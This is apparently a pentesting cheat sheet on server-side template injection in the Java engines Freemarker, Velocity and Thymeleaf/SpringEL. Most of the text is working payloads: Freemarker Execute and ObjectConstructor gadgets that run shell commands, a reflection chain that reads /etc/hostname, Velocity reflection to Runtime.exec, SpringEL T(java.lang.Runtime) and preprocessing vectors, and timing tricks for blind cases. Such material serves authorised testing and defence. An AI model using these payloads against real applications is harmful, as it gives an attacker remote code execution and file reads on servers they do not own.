# SSTI — Java/JVM engines (Freemarker, Velocity, Thymeleaf/SpringEL)

All three reach `Runtime`/`ProcessBuilder`; which class-access surface is open depends on the engine and its sandbox/resolver config. If the template sink is closed but a serialized blob is reachable, pivot to `web-injection-deserialization`.

## Freemarker

**Mechanism** — the `?new()` built-in instantiates a named class; `freemarker.template.utility.Execute`
runs a shell command and returns its output inline.
```
${7*7}                                                       # 49 → evaluation
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
${ "freemarker.template.utility.Execute"?new()("id") }
# when Execute is blocked, ProcessBuilder via ObjectConstructor:
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${ oc("java.lang.ProcessBuilder",["/bin/sh","-c","id"]).start() }
```
**Caveat** — Freemarker can restrict `?new()` via `TemplateClassResolver` (`SAFER_RESOLVER` /
`ALLOWS_NOTHING_RESOLVER`); if `?new()` is blocked, the app set a resolver — check version/config.

With `?new()` refused, walk from an object in the model (here `product`) to a file read (Java 9+; the answer is the
bytes in decimal). Take one of an application or library class: a JDK object has no code source, and the walk fails on
null:
```
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('file:///etc/hostname').toURL().openStream().readAllBytes()?join(" ")}
```
From FreeMarker 2.3.30 expect `getCodeSource` to be refused unless the app set the legacy member policy: send it once,
then try the object's own methods (`detection-oracle.md`, "Application objects in the context").

## Velocity

**Mechanism** — reflection from any object to `java.lang.Runtime`.
```
#set($x=7*7)$x                                               # 49 → evaluation
#set($e="e")
#set($rt=$e.getClass().forName("java.lang.Runtime"))
#set($proc=$rt.getMethod("getRuntime",null).invoke(null,null).exec("id"))
$proc.waitFor()
# read output (or use ProcessBuilder redirectErrorStream for a combined stream):
#set($is=$proc.getInputStream())#set($br=$e.getClass().forName("java.io.BufferedReader"))...
```

## Thymeleaf / SpringEL

**Mechanism** — Thymeleaf expression contexts evaluate SpringEL; `T(...)` references a type → static
method RCE. The **preprocessing** `__${...}__` runs *before* normal evaluation, reaching SSTI even
where the value looks like a plain attribute; a user-controlled **view/fragment name** returned by a
controller also evaluates as an expression.
```
${T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/sh','-c','id>/tmp/o'})}
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x       # preprocessing vector
# Spring view-name SSTI: controller returns "fragment :: __${...}__" from user input
```
**Caveat** — this is the same SpringEL surface abused by Spring EL/deserialization gadget chains — see
`web-injection-deserialization`.

**Blind oracle** — Freemarker `Execute` returns output inline; for Velocity/Thymeleaf force output into
an exception message, or use `ProcessBuilder("sleep","5")` / `exec('sleep 5')` for a timing signal.
